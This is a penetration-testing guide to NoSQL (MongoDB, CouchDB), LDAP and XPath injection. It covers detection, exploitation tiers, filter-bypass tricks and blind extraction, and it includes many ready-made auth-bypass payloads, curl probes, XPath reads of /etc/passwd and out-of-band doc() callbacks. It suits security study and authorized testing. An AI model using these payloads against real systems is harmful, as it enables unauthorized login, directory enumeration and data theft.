# 02 — NoSQL, LDAP, and XPath Injection

> **Level:** Zero → Research · **Impact:** Auth bypass → data extraction → directory/XML disclosure → chained takeover · **CWE-943 / CWE-90 / CWE-643** · **OWASP A03:2021**

---

## TL;DR

NoSQL injection, LDAP injection, and XPath injection are the same bug in three grammars: **user input becomes query structure instead of a value**. In MongoDB the usual vector is an object where the code expects a string (`{"$ne":"x"}`, `{"$gt":""}`, `{"$regex":"^a"}`); in LDAP it is filter metacharacters (`*`, `(`, `)`, `|`, `&`); in XPath it is a quote plus boolean expression. The reliable path is: **baseline → paired negative control → confirm with a second operator/syntax → extract minimally → stop**. Typed inputs, allowlisted keys, and parameterized query builders remove the root cause; `$where`/JavaScript execution and unnecessary directory attributes are secondary risks.

---

## 1. First principles

### 1.1 The broken trust boundary

All three interpreters parse a structured query against a data store:

| Interpreter | Data model | Query is built from | Boundary is broken when |
|---|---|---|---|
| **MongoDB / CouchDB / Elasticsearch** | JSON documents | JSON filter, aggregation pipeline, query DSL | A user-supplied object is passed as a filter, or a string is interpolated into `$where`, script, or query_string |
| **LDAP** | Directory entries (attributes) | RFC 4515 filter string, base DN, scope | User input is concatenated into a filter without escaping, or into a DN without DN escaping |
| **XPath** | XML tree | XPath expression against a document | User input is concatenated into a predicate, string literal, or function |

Textbook syntax:

```js
// Express + MongoDB: user controls a nested object
const user = await db.collection('users').findOne({
  username: req.body.username,
  password: req.body.password
});
```

Input `{"username":"admin","password":{"$ne":"x"}}` turns the password comparison into the MongoDB operator `$ne` ("not equal"). Any stored password hash that is not `"x"` matches, so the first document with username `admin` is returned. The data never became a string; the **shape** of the input became query operators.

For LDAP:

```java
String filter = "(&(uid=" + user + ")(userPassword=" + pass + "))";
NamingEnumeration<?> res = ctx.search("ou=people,dc=example,dc=example", filter, controls);
```

The application intends `uid=alice AND password=secret`. Input `admin)(|(uid=*` in `user` produces:

```text
(&(uid=admin)(|(uid=*)(userPassword=x))
```

which is still valid RFC 4515 grammar: `uid=admin AND (uid present OR userPassword=x)`. The OR branch short-circuits the password check.

For XPath, with `//users/user[username='alice' and password='secret']`, the input `' or 1=1 or '` in the username field produces:

```xpath
//users/user[username='' or 1=1 or '' and password='secret']
```

`and` binds tighter than `or`, so the expression is true regardless of the password.

### 1.2 Why it still exists

- **Dynamic languages accept objects where strings are expected.** `express.json()` and `express.urlencoded({extended:true})` happily produce nested objects; `req.body.password.$ne` is then passed to the driver.
- **Query builders accept raw fragments.** MongoDB `$where`, `$expr`, aggregation stages, Elasticsearch Query DSL merges, CouchDB Mango selectors.
- **Authentication is delegated to a query.** `findOne({username, password})` bypasses the need to reason about password hashes; any operator that alters the predicate breaks auth.
- **LDAP filter strings are assembled by hand.** Common in Java JNDI, Spring LDAP, Python `python-ldap`, .NET `DirectorySearcher`, PHP `ldap_search`.
- **XPath is embedded in XML-heavy stacks.** SOAP security filters, SAML attribute mapping, XSLT rule engines, legacy Java/.NET XML config and search features.
- **Input validation checks strings only.** If validation runs before JSON parsing, or only rejects `$` in string values, nested operator objects pass through.

### 1.3 Variants map

| Variant | Oracle | Typical goal |
|---|---|---|
| **Operator injection** (MongoDB `$ne`, `$gt`, `$regex`, `$in`, `$exists`) | Login success/failure, JSON response change | Auth bypass, blind field extraction |
| **Logical filter injection** (LDAP `*`, `|`, `&`, `!`) | Search result count, login success | Auth bypass, directory enumeration, blind attribute read |
| **Boolean XPath injection** | Node found / not found, login success | Auth bypass, blind XML extraction |
| **`$where` / `$function` JavaScript** | Boolean, timing, errors | Predicate control where entire filter is user-controlled |
| **`$expr` / aggregation injection** | Boolean, pipeline results | Field-to-field comparison, blind extraction in `$match` |
| **XPath 2.0 function abuse** | Errors, timing, callbacks | File read via `unparsed-text()`, SSRF via `doc()` in permissive engines |
| **Related store injection** (CouchDB, Elasticsearch, Redis) | Query/command effects | Selector/script abuse, Redis command injection via SSRF or concatenation |
| **Second-order** | Stored filter evaluated later | Admin search/report or background job processes attacker JSON/LDAP/XPath |

---

## 2. Where it lives

| Surface | Typical sink | Notes |
|---|---|---|
| JSON login / registration | `findOne({username, password})` | Send nested objects; check whether password hashing runs before or after the query |
| Form login on Node/PHP | `password[$ne]=x` | Works only if body parser creates nested objects and the object reaches the query |
| Search, filters, facets | JSON `filter` object merged into `find()` / `$match` | `$expr`, `$where`, `$lookup`; test only with authorization |
| REST bulk endpoints | Array of filters or update documents | Update operators (`$set`, `$rename`) may be injected too |
| Mongoose / ODM apps | Query objects, `.where()`, `$where` strings | `strictQuery`, casting and sanitization affect shape; test actual behavior |
| LDAP-backed login / SSO | `(&(uid=$u)(userPassword=$p))` or search-then-bind | Search-bind flows may need different proof than attribute-compare flows |
| Corporate directory search | `(cn=$q)`, `(|(uid=$q)(mail=$q))` | User enumeration, attribute disclosure, AD group/ACL reconnaissance |
| Password-reset lookup | `(&(mail=$email)(objectClass=person))` | Wildcard injection → account enumeration / reset-target confusion |
| XML/SOAP login or config | `//user[username='$u' and password='$p']` | Also XSLT `select` expressions driven by user data |
| GraphQL with JSON scalar | Resolver passes object to Mongo | Only when schema allows an object/JSON scalar where a `String` is expected |
| Integrations/webhooks | External IDs, filters, LDAP sync jobs | Second-order: stored payload runs in scheduled sync |

---

## 3. Detection ladder

### Level 0 — Recognize the signs

- Error strings: `Cast to ObjectId failed`, `unknown operator: $ne`, `MongoServerError`, `Invalid search filter`, `LDAP: error code 34` (`Invalid DN syntax`), `javax.naming.directory.InvalidSearchFilterException`, `XPathException`, `xmlXPathEval`, `SimpleXMLElement`.
- Endpoints accepting JSON objects, nested query parameters, `filter=`, `where=`, `search=`, `q=`, `username=`, `email=`.
- Login/API behavior suggesting credentials are compared inside the data store rather than in application code.
- Directory features: employee search, org chart, SSO/LDAP settings, group lookup.
- XML-heavy features: SOAP, SAML, XSLT rendering, XML import/export.

### Level 1 — Probe with paired negative controls

**MongoDB JSON body** (test account in a lab or in-scope environment):

```http
POST /api/auth/login HTTP/1.1
Content-Type: application/json

{"username":"admin","password":"wrong"}            → 401 (negative baseline)
{"username":"admin","password":{"$eq":"wrong"}}    → 401 (same object shape, false)
{"username":"admin","password":{"$ne":"wrong"}}    → 200/302 (candidate)
{"username":"admin","password":{"$ne":"__zzz__"}}  → 200/302 (confirmation)
```

`$gt` is a second independent probe: `{"username":"admin","password":{"$gt":""}}` matches non-empty strings. If the endpoint always returns 200, compare response body, `Set-Cookie`, or redirect target.

**MongoDB URL-encoded** (Express `extended:true` in v4, or configured in v5; PHP arrays):

```http
username=admin&password=wrong
username=admin&password[$ne]=wrong
username=admin&password[$gt]=
username[$ne]=nosuch&password[$ne]=nosuch
```

Node note: Express 4's default query parser is `extended` (uses `qs`, so `?password[$ne]=x` becomes an object). Express 5 defaults to `simple` (no nested query objects); body parsing still depends on `express.urlencoded({extended:true})`. `extended:false` uses Node's `querystring`, which leaves `password[$ne]` as a literal key.

**LDAP** (lab template `(&(uid=USER)(userPassword=PASS))`):

```text
baseline:  uid=alice,  pass=wrong          → fail
negative:  uid=alice)(|(uid=zzzz*, pass=x  → fail  (same payload shape, false branch)
positive:  uid=alice)(|(uid=*,       pass=x  → success (password check neutralized)
probe:     uid=*,      pass=*              → success only if the app treats any search hit as login
```

The positive payload builds `(&(uid=alice)(|(uid=*)(userPassword=x))`; the `uid=*` presence test is true for every entry that has a `uid`. The negative control builds `(&(uid=alice)(|(uid=zzzz*)(userPassword=x))`, which is false unless such a `uid` exists. Some apps use `mail`, `cn`, `sAMAccountName`, or `userPrincipalName` instead of `uid`; adapt the attribute and test its existence first.

**XPath**:

```text
baseline:   username=alice&password=wrong
negative:   username=' or 1=2 or '&password=x   → fail
positive:   username=' or 1=1 or '&password=x   → success
two-field:  username=' or '1'='1&password=' or '1'='1
```

If only one field is injectable, use `' or (CONDITION) or '1'='2` to absorb the trailing `and password='...'` clause. If the string uses double quotes, use `"`. If the error page shows a trailing quote position, the context may be unquoted numeric: `1 or 1=1`.

### Level 2 — Confirm with a second, independent primitive

- **MongoDB**: confirm with `$gt` and `$regex` (`{"$regex":"^.*$"}`) after `$ne` works. Check whether the response actually creates a session for `admin` (fetch `/api/me` or inspect `Set-Cookie`) — a 200 with "invalid credentials" in JSON is not a bypass.
- **LDAP**: confirm with a second logical injection (for example `alice)(|(mail=*` if `mail` is present on the record) or with `uid=*` / `userPassword=*` in the two-field template. If the application performs search-then-bind, filter injection alone may only change *which DN is selected*; a subsequent bind with the wrong password will fail. Verify the auth flow before claiming bypass.
- **XPath**: confirm a known-true and known-false branch (`1=1` vs `1=2`, `substring(password,1,1)='a'` vs `='zz'`). For data extraction, read a marker from your own test record first, then demonstrate the target record with one minimal value.

A single 500 error after injecting `'` or `*` is only a hint. Require a **paired control of the same shape** whose only change is the truth value or operator semantics.

### Level 3 — Characterize the backend and syntax

| Target | Probes | What to record |
|---|---|---|
| MongoDB | JSON vs form; nested objects in query vs body; `$ne`, `$gt`, `$regex`, `$in`, `$exists`; top-level `$where`/`$expr` acceptance | Driver/ODM errors, operator allow/deny, whether user object is spread into filter |
| CouchDB | `POST /db/_find` selector object; `$gt`, `$ne`, `$regex` | Selector injection through proxy routes; exposed `_all_docs`/design docs |
| Elasticsearch | Query DSL field merged from user input; `query_string` query; scripting enabled or not | Whether user JSON becomes `query`, `script`, or `aggs`; error verbosity |
| LDAP | Which filter attributes exist and are indexed; wildcard placement (`a*`, `*a`, `*a*`); `>=`/`<=`; extensible match | Base DN, bind account, readable attributes, case matching rules |
| XPath | `true()`/`false()`, `string-length()`, `substring()`, `contains()`, `normalize-space()`; `matches()` or `lower-case()` acceptance | XPath 1.0 vs 2.0 engine, error reflection, external function access |

### Level 4 — Edge cases and filters

- JSON unicode escapes (`{"\u0024ne":"x"}`) decode to `$ne`; WAFs that inspect raw JSON may miss them.
- Duplicate JSON keys (`{"password":"x","password":{"$ne":"x"}}`) resolve last-key-wins in `JSON.parse`; a WAF may inspect the first.
- Alternate content types: JSON body sent as `text/plain`, or form body with a JSON `Content-Type`, depending on the framework's parsers.
- Charset and double-encoding tricks for LDAP: `%2a` (`*`), `%28`/`%29`, `%5c`, double-encoded `%252a`; null byte `%00`/`\00` truncates only in legacy/buggy stacks.
- MongoDB server-side JavaScript can be disabled (`--noscripting` / `security.javascriptEnabled: false`, MongoDB 4.4+ config file); do not assume `$where` works.
- XPath 2.0 features (`matches()`, `lower-case()`, `ends-with()`, `doc()`, `unparsed-text()`) may work in Saxon/elementpath but not in PHP `DOMXPath` or `lxml` (XPath 1.0).

---

## 4. Exploitation ladder

> **Impact tiers:** T1 read-only/own-account proof · T2 auth bypass or limited data read · T3 broad directory/XML extraction or privileged access · T4 host/cloud impact via a chain. Stop at the lowest tier that proves the finding unless the engagement explicitly authorizes higher impact.

### 4.1 T1 — Minimal proof

**MongoDB** (own test account; confirm identity after login):

```http
POST /api/auth/login HTTP/1.1
Content-Type: application/json

{"username":"test-user","password":{"$ne":""}}
```

A successful response must be followed by `GET /api/me` (or equivalent) showing the `test-user` principal. If the query returns the first matching user regardless of username, the landed identity may be an admin account — note it, log out, and do not perform privileged actions.

**LDAP** (in-scope test account, lab filter):

```text
username = test-user)(|(uid=*    password = x
→ (&(uid=test-user)(|(uid=*)(userPassword=x))   # matches test-user without valid password
negative: username = test-user)(|(uid=zzzz*  password = x → no match
```

**XPath** (lab login):

```http
POST /login HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=alice' or 1=1 or '&password=x                 # positive
username=alice' or 1=2 or '&password=x                 # negative control
```

Report: "Authentication bypass — filter/query predicate influenced via [source]; paired controls; session confirmed as [principal]."

### 4.2 T2 — Authentication bypass and data access

**MongoDB operator injection → auth bypass**

```json
{"username":"admin","password":{"$ne":"x"}}
{"username":"admin","password":{"$gt":""}}
{"username":"admin","password":{"$regex":"^.*$"}}
{"username":"admin","password":{"$exists":true}}
{"username":{"$in":["admin"]},"password":{"$ne":"x"}}
{"username":{"$regex":"^adm"},"password":{"$ne":"x"}}
```

Preconditions and limits:

- These work when the credentials object flows into a query where the stored field is compared directly (plaintext, precomputed hash, or direct field comparison in the DB). If the code first fetches the user by username and then calls `bcrypt.compare(String, hash)`, an object password normally fails or throws.
- If the app wraps the filter as `{ $and: [ {username: req.body.username}, {password: req.body.password} ] }`, injecting only a nested operator still works, but top-level `$or`/`$where` does not.
- If the app spreads `req.body` into `find()` (`db.users.find({...req.body})`), top-level keys are injectable: `{"$or":[{}, {"username":"admin"}],"password":{"$ne":"x"}}`.
- Unbounded regexes (for example `(a+)+$`) can cause ReDoS. Use short anchored regexes only; never use this as a denial-of-service test.

**MongoDB blind regex extraction** (single-field oracle, for example a reset-token lookup or your own test user's field):

```json
{"email":"test-user@example.test","resetToken":{"$regex":"^a"}}
{"email":"test-user@example.test","resetToken":{"$regex":"^b"}}   # false control
```

Extract a secret character by character only if the oracle is stable. Stop at a short prefix or one token — enough to prove access; do not dump every user's password hash. If the target is a bcrypt hash (`$2b$`, `$2a$`, `$2y$`), extracting it is still only a hash: report exposure, do not attempt cracking unless authorized.

**LDAP auth bypass and enumeration**

Assumed query: `(&(uid=USER)(userPassword=PASS))`; the app treats a search hit as authenticated.

```text
username: admin)(|(uid=*                     password: x    → uid=admin AND (uid present OR ...)
username: admin)(|(userPassword=*            password: x    → uid=admin AND (userPassword present OR ...)
username: *                                  password: x    → first entry with any uid and matching password
username: *                                  password: *    → first entry having both uid and userPassword
username: admin)(&(objectClass=*             password: x    → valid when admin has objectClass
```

The first payload builds `(&(uid=admin)(|(uid=*)(userPassword=x))`. The wildcard is a **presence filter**, not a value comparison: `(uid=*)` is true for every entry with a `uid` attribute.

If the application does **search-then-bind** (search by user filter, then `bind(dn, suppliedPassword)`):

- Filter injection can select a different DN (for example, `*` picks the first entry). The following bind still requires that entry's password unless the code binds anonymously, ignores bind errors, or reuses a service credential.
- Test by observing whether a wrong password still fails after DN selection. If bind fails, the injection may only be an enumeration/information leak, not auth bypass.
- In Active Directory, `userPassword` is not a readable attribute (`unicodePwd` is write-only over LDAPS); AD apps usually search `(&(objectClass=user)(sAMAccountName=USER))` then bind. Adapt payloads to the real attribute and flow.

**Blind LDAP attribute extraction** (boolean oracle: "results found" vs "no results" on `(&(objectClass=person)(uid=INPUT))`):

```text
INPUT = admin)(mail=a*)          → (&(objectClass=person)(uid=admin)(mail=a*))
INPUT = admin)(mail=b*)          → false control
INPUT = admin)(description=a*)   → next prefix once one attribute is found
INPUT = admin)(sAMAccountName=a*)
```

Each prefix narrows the value one character at a time. Use an attribute and prefix you already verified; check whether matching is case-ignoring (`caseIgnoreMatch`) before assuming case is recoverable. For a value you cannot read at all, try ordering comparisons if the attribute has an ordering rule, or `(attr=*needle*)` any-substring tests; they prove existence of a substring, not its position.

**AD attributes worth checking (if readable by the bind account)**

| Attribute | Why it matters |
|---|---|
| `sAMAccountName`, `userPrincipalName`, `mail`, `displayName` | Identity, targeting, password-reset flows |
| `memberOf` | Direct group membership (nested group chain not included) |
| `userAccountControl` | Bit flags: disabled, password never expires, smartcard required, etc. Use LDAP bitwise matching rule `1.2.840.113556.1.4.803` |
| `servicePrincipalName` | Kerberos service accounts, Kerberoasting candidates |
| `description`, `info`, `comment` | Operators often leave passwords/hints here |
| `pwdLastSet`, `lastLogonTimestamp`, `accountExpires` | Stale/privileged accounts, timing signals |
| `ms-Mcs-AdmPwd` / `msLAPS-Password` | LAPS secrets — only if ACLs permit; never assume default readability |
| `adminCount`, `member`, `managedBy` | Privileged group mapping and delegated admin paths |

**XPath authentication bypass and XML extraction**

```text
Single injected field:     ' or 1=1 or '              → true
Paired field:              ' or '1'='1  (both fields)
Double-quote context:      " or 1=1 or "
Numeric context:           1 or 1=1
Blind condition:           ' or (username='admin' and substring(password,1,1)='a') or '1'='2
Next character:            ... substring(password,1,2)='ab' ...
Length:                    ... string-length(password)=32 ...
XPath 2.0 regex:           ... matches(password,'^[a-f0-9]{32}$') ...   (engine-dependent)
Attribute-based XML:       ' or (username='admin' and substring(@password,1,1)='a') or '1'='2
```

Why `' or 1=1 or '` works with only one injectable field: it closes the `username` literal, adds an always-true disjunction, reopens an empty literal, and leaves the trailing `and password='x'` bound to the false branch. With `and`-higher-precedence semantics, `(username='') OR (1=1) OR ('' AND password='x')` is true.

XPath 1.0 functions for blind extraction: `string-length()`, `substring()`, `contains()`, `starts-with()`, `normalize-space()`, `translate()`, `concat()`, `string()`, `name()`, `count()`. XPath 2.0 adds regex and Unicode helpers: `matches()`, `replace()`, `tokenize()`, `lower-case()`, `upper-case()`, `ends-with()`, `string-to-codepoints()`, `codepoints-to-string()`.

### 4.3 T3 — Higher-impact extraction and query control

**MongoDB aggregation / `$expr` / `$function`** — these require the attacker's object to become a full filter or pipeline stage, not merely a nested value inside a field:

```json
{"$expr":{"$eq":[{"$substrCP":["$password",0,1]},"a"]}}
{"$expr":{"$regexMatch":{"input":"$resetToken","regex":"^a"}}}
{"$expr":{"$gt":[{"$strLenCP":"$password"},0]}}
{"$expr":{"$function":{"body":"function(v){ return v.length > 0; }","args":["$password"],"lang":"js"}}}
```

- `$expr` is valid inside `$match` and top-level `find` filters.
- `$where` is valid in `find` (top-level), not inside `$match`; it runs server-side JavaScript against each document using `this`:

```json
{"$where":"this.username == 'admin' && this.password.length > 0"}
{"$where":"function(){ return this.resetToken && /^a/.test(this.resetToken); }"}
```

- An operator injected as a **field value** (for example under `password:`) becomes `{password: {"$expr": ...}}` and is normally rejected as an unknown operator. Observe the error to learn where the object is inserted.
- Server-side JS has no `require`, filesystem, or network API; `$where`/`$function` is not OS RCE. It can still read document fields in scope, consume CPU, and expose logic. Use tiny scripts; never call `sleep()` with large values or run runaway regexes.
- If user input reaches a full aggregation pipeline, consider `$lookup` (cross-collection reads), `$merge`/`$out` (write impact — do not run), and `$function`; escalating to writes is T4 and needs explicit authorization.

**XPath 2.0 external function surface** (permissive processors only, e.g., Saxon with external access enabled):

```xpath
doc('http://$COLLAB/xpath-probe')                       (: callback if HTTP resolver allowed :)
doc-available('file:///etc/passwd')
contains(unparsed-text('/etc/passwd'),'root')
string-length(unparsed-text('/etc/passwd')) > 0
collection('file:///var/xml/')
```

Use these only in a lab or with explicit permission. Most default web setups use XPath 1.0 or disable `doc()`/`unparsed-text()`/network resolvers; a failed request/error is a valid negative result. XPath 2.0 `error()` or type errors can produce error-based oracles only when exception text is reflected.

**Related stores (same family, different grammar)**

- **CouchDB**: `_find` accepts Mango selectors. If a proxy merges user JSON into `selector`, operator injection applies:

```json
POST /db/_find
{"selector":{"username":"admin","password":{"$ne":""}}}
```

Also test whether `_all_docs`, design documents, or `_users` are exposed through the app's proxy. CouchDB 2.x+ requires an admin account for server administration; never assume "Admin Party" default.

- **Elasticsearch**: if user input is merged into `query` or `script`, JSON operator injection can alter the query. `query_string` parameters accept field selectors and wildcards; scripts run in the Painless sandbox and are constrained. Test with a benign boolean difference on an index you own; do not run expensive scripts or `script_fields` over large indices.
- **Redis**: not a query language, but command/argument injection when commands are built from strings, or via SSRF to a reachable Redis instance. `KEYS *`/`SCAN` enumerate keys; `FLUSHALL`, `CONFIG SET`, and `EVAL` are dangerous. Never run destructive Redis commands on a live target; report the reachable command surface and chain via [06-ssrf.md](06-ssrf.md) / [chains/01-ssrf-to-cloud.md](../chains/01-ssrf-to-cloud.md).

---

## 5. Contexts and payloads

### 5.1 MongoDB quick payloads

| Context | Payload | Expected effect |
|---|---|---|
| JSON body, direct filter field | `{"username":"admin","password":{"$ne":"x"}}` | Auth bypass when password is compared in-query |
| JSON body, second operator | `{"username":"admin","password":{"$gt":""}}` | Matches any non-empty string value |
| Regex oracle | `{"username":"admin","password":{"$regex":"^a"}}` | True/false response reveals first character |
| Regex any-value | `{"username":"admin","password":{"$regex":"^.*$"}}` | Matches any string (not `null`/missing) |
| Exists oracle | `{"username":"admin","password":{"$exists":true}}` | Tests field presence |
| In-list | `{"username":{"$in":["admin","root"]},"password":{"$ne":"x"}}` | Tests multiple candidate usernames |
| Top-level OR (spread/full filter) | `{"$or":[{"username":"admin"},{"username":"root"}],"password":{"$ne":"x"}}` | Matches either user |
| Top-level `$where` | `{"$where":"this.username == 'admin' && this.password.length > 0"}` | JS predicate; disabled if server-side JS is off |
| `$expr` in `$match` | `{"$expr":{"$eq":[{"$substrCP":["$password",0,1]},"a"]}}` | Field function predicate without `$where` |
| Form-urlencoded (Express extended) | `username=admin&password[$ne]=x` | Parser creates `{password:{ $ne:"x" }}` |
| PHP-style array | `username=admin&password[$ne]=x` | Only if body parser yields an array and app passes it as filter |
| GraphQL JSON scalar | `variables:{"input":{"username":"admin","password":{"$ne":"x"}}}` | Only if resolver accepts arbitrary JSON |

`$nin` with an empty array (`{"$nin":[]}`) matches every document (including those missing the field) and is another independent bypass confirmation when operators are accepted.

### 5.2 LDAP filter grammar and payloads

RFC 4515 filter essentials:

```text
filter      = "(" filtercomp ")"
filtercomp  = and / or / not / item
and         = "&" filterlist          ; all must match
or          = "|" filterlist          ; any may match
not         = "!" filter              ; negation
item        = simple / present / substring / extensible
simple      = attr filtertype assertionvalue   ; =, ~=, >=, <=
present     = attr "=*"
substring   = attr "=" [initial] any [final]   ; e.g. (mail=adm*), (mail=*@example.test)
```

Metacharacters to inject: `*` (wildcard/presence), `(` and `)` (grouping), `&`, `|`, `!` (boolean). Literal `*`, `(`, `)`, `\`, and NUL must be escaped in values as `\2a`, `\28`, `\29`, `\5c`, `\00` (octet escapes are case-insensitive hex). Escaping is the fix; filtering these characters out is fragile.

| Injection point | Template | Input | Resulting filter / effect |
|---|---|---|---|
| User field, password checked in filter | `(&(uid=u)(userPassword=p))` | `admin)(|(uid=*` | `(&(uid=admin)(|(uid=*)(userPassword=x))` → password neutralized |
| Same, false control | same | `admin)(|(uid=zzzz*` | False unless a `uid` starts with `zzzz` |
| Both fields | same | `*` / `*` | `(&(uid=*)(userPassword=*))` → first entry with both attributes |
| User lookup only | `(uid=u)` | `*` | Returns first entry; check what the app does with it |
| Search template | `(&(objectClass=person)(uid=u))` | `admin)(mail=a*` | Adds `AND mail starts with a` for blind extraction |
| OR-template | `(|(uid=u)(mail=u))` | `*)(uid=*` | Broadens result set; verify parser/trailing behavior |
| Password field OR-template | `(&(uid=u)(userPassword=p))` | `x)(|(userPassword=*` | `(&(uid=u)(userPassword=x)(|(userPassword=*))` → wrong for admin if `x` false; do not use blindly |
| Classic trailing payload | `(&(uid=u)(userPassword=p))` | `*)(uid=*))(|(uid=*` | `(&(uid=*)(uid=*))(|(uid=*)(userPassword=p))` — relies on the API ignoring trailing filter text; test with negative control in lab |

Active Directory specifics:

```text
(objectClass=user)(
&(objectCategory=person)(objectClass=user)
(sAMAccountName=admin*)
(userAccountControl:1.2.840.113556.1.4.803:=2)        # disabled accounts (bit 2)
(!(userAccountControl:1.2.840.113556.1.4.803:=2))      # enabled accounts
(memberOf:1.2.840.113556.1.4.1941:=CN=Domain Admins,CN=Users,DC=example,DC=test)  # recursive group match
```

AD notes:

- `objectCategory` is indexed and typical in AD queries; `objectClass` is multi-valued. Filters are case-insensitive for most string attributes.
- `userPassword` is not an AD attribute; `unicodePwd` cannot be read, only written over LDAPS. Do not build AD proof around reading `unicodePwd`.
- `memberOf` gives direct/primary groups; `LDAP_MATCHING_RULE_IN_CHAIN` (`1.2.840.113556.1.4.1941`) enables recursive matching on AD.
- Filters are normally generated using an LDAP library that may reject malformed syntax or trailing data. Always capture the server response; a rejected injection is not a bypass.

Null bytes and encoding:

- `%00` / `\00` can terminate C-string filters or DNs in old or non-conforming stacks. Modern LDAP SDKs typically reject NUL or treat it as an invalid assertion value; test only in labs with a negative control.
- Double-encoding (`%2528` for `%28`) helps only if one layer decodes after a filter check.
- DNs are a separate grammar: if input goes into a DN (`uid=INPUT,ou=people,...`), inject DN separators (`,`, `+`, `=`, `\`) rather than RFC 4515 metacharacters. DN escaping uses `\,` `\+` `\"` `\\` `\<` `\>` `\;` and leading `#`/space rules; never treat DN escaping and filter escaping as interchangeable.

### 5.3 XPath payloads

Assume `//users/user[username='USER' and password='PASS']` (element form) or `//users/user[@username='USER' and @password='PASS']` (attribute form).

```xpath
' or 1=1 or '                                         (single injectable field)
' or '1'='1                                           (both fields)
" or 1=1 or "                                         (double-quoted literal)
' or (username='admin' and substring(password,1,1)='a') or '1'='2   (blind char test)
' or (username='admin' and string-length(password)=32) or '1'='2    (length test)
' or (username='admin' and contains(password,'abc')) or '1'='2      (substring test)
' or (username='admin' and matches(password,'^[0-9a-f]+$')) or '1'='2  (XPath 2.0 only)
```

Attributes: replace `password` with `@password`. For XML where each user is a separate document (SOAP/SAML mapping), select the document root first, for example `//user[1]` or `/*[1]`.

XPath 1.0 is weakly typed and has no string concatenation operator; use `concat()`. There is no comment syntax, so always balance quotes and parentheses. In error-based contexts, test whether a `DOMXPath`/XPath error is shown; in blind contexts prefer a single literal with a stable true/false difference.

### 5.4 Invocation examples

```bash
# MongoDB JSON login probe (safe, lab/test account)
curl -sk -c cookies.txt -X POST "https://$TARGET/api/auth/login" \
  -H 'Content-Type: application/json' \
  -d '{"username":"test-user","password":{"$ne":"x"}}'

# Mongo form-urlencoded probe (Express extended / PHP array)
curl -sk -c cookies.txt -X POST "https://$TARGET/api/auth/login" \
  -d 'username=test-user&password[$ne]=x'

# LDAP login probe (URL-encoded: ) ( | * become %29%28%7c%2a)
curl -sk -X POST "https://$TARGET/login" \
  --data-urlencode 'username=test-user)(|(uid=*' \
  --data-urlencode 'password=x'

# XPath login probe
curl -sk -X POST "https://$TARGET/login" \
  --data-urlencode "username=test-user' or 1=1 or '" \
  --data-urlencode 'password=x'
```

---

## 6. Bypass matrix

| Defense / filter | What it blocks | Bypass idea | Example |
|---|---|---|---|
| Rejects keys containing `$` in raw body | Naive JSON operator injection | JSON unicode escapes, duplicate keys, alternate parser layer, form nesting after middleware | `{"password":{"\u0024ne":"x"}}` |
| `express-mongo-sanitize` or similar middleware | Strips `$`/`.` keys from parsed objects | Check middleware order and all transports (query/params/headers/GraphQL); string interpolation into `$where`; nested arrays; alternate body parser | `?password[$ne]=x` via `qs` if middleware misses query; JSON array of objects |
| Type check `typeof password === 'string'` | Object operators | If check is after query, useless; if only on one field, inject another field; top-level spread keys | `username[$ne]=nosuch&password=known` |
| Blocks `$where` / disables JS | JS predicates | Use `$ne`/`$gt`/`$regex` operators, `$expr` with aggregation operators, or `$function` if enabled | `{"password":{"$gt":""}}` |
| `$` and `.` stripped from keys | Mongo operator injection | Alternate encoding, arrays, second-order storage, or a non-Mongo backend | Store object in a field that is later used as filter |
| LDAP metacharacter denylist (`*()|&!`) | Direct filter injection | Alternate encoding, double encoding, DNs, Unicode normalization, LDAP wildcards absent from blocklist if incomplete | `%28` → `(` if decoded after validation; DN injection `x,ou=admins` |
| LDAP escaping only in some fields | Both-field template | Escape mismatch between `uid` and `password`; DN vs filter context | Inject through unescaped `cn` or `mail` lookup |
| WAF blocks `' or 1=1` | Literal XPath payload | Alternate boolean syntax, double quotes, numeric context, split strings with `concat()`, function-based condition | `' or 2>1 or '` / `" or 1=1 or "` / `' or (1=1) or '` |
| Blocks XPath functions | Function extraction | Use operators and comparisons (`=`), node-set tests, or attribute existence; XPath 2.0 alternatives | `' or (username='admin' and password) or '1'='2` (non-empty node is true) |
| LDAP library rejects trailing filter text | Classic `*)(uid=*))(...)` payload | Use balanced logical injection inside the template instead of trailing garbage | `admin)(|(uid=*` |
| XPath 1.0 engine | XPath 2.0 functions | Avoid `matches()`/`lower-case()`; use `substring()` / `translate()` / `string-length()` | `substring(password,1,1)='a'` |
| Rate limiting / lockout | High-volume blind extraction | Minimize requests: extract only a prefix/length; binary-search where ordering exists; slow down | Stop after proof; do not dump |

---

## 7. Blind / OOB / edge cases

### 7.1 Choosing the oracle

| Situation | Best oracle | Notes |
|---|---|---|
| Login response leaks success vs failure | Auth bypass boolean | Confirm session identity, not just HTTP 200 |
| Search endpoint returns count or "found" | Boolean | Pair every condition with a false control |
| Only timing differs | Time-based | MongoDB `$where` JS `sleep(ms)` or expensive nested/pipeline queries; LDAP filter cost via large wildcard/negation; XPath regex/backtracking. Use tiny delays only; DoS risk |
| Error text is reflected | Error-based | XPath 2.0 `error()`/cast errors; malformed LDAP filter errors; Mongo `$expr` type errors |
| No response difference, egress allowed | OOB | XPath 2.0 `doc('http://$COLLAB/...')` only in permissive engines; Mongo/LDAP generally have no network primitives from query syntax |

**Time-based caution:** timing probes can tie up database/directory workers. Use small delays (100–500 ms) and low request counts, or avoid timing entirely if a boolean oracle exists.

### 7.2 Blind MongoDB via `$where` (only if full filter control)

```json
{"$where":"this.username == 'admin' && /^a/.test(this.password)"}
{"$where":"this.username == 'admin' && this.password.length > 0"}
```

A single `$where` payload that times out consistently vs a false condition confirms JS execution; keep `sleep()` minimal and never send it to production without approval. If JS is disabled, expect an error such as `$where is not allowed` or a generic failure; fall back to `$expr`.

### 7.3 Blind LDAP edge cases

- **Trailing-data tolerance:** the classic `*)(uid=*))(|(uid=*` payload relies on the LDAP library ignoring extra top-level filter text after the first balanced filter. Some libraries throw `Invalid search filter`; others accept it. Always test a paired false variant.
- **Wildcard placement:** `(attr=adm*)` (initial), `(attr=*adm)` (final), `(attr=*adm*)` (any). `(attr=*)` tests attribute presence, not a truth value. `(&(attr=*)(!(attr=*)))` is an always-false control if you need one.
- **Case and normalization:** many directory attributes use case-ignore matching; XPath and MongoDB regex are case-sensitive by default (`i` option / regex flags change that).
- **Paged or size-limited results:** a true condition may still return zero displayed rows if a filter/ACL excludes them; compare server-side counts or status changes, not just visible rows.
- **Referrals and AD:** partial results may hide matches in other domain partitions; note `referrals` behavior.

### 7.4 XPath blind edge cases

- `normalize-space()` around a value avoids false negatives from XML indentation/newlines.
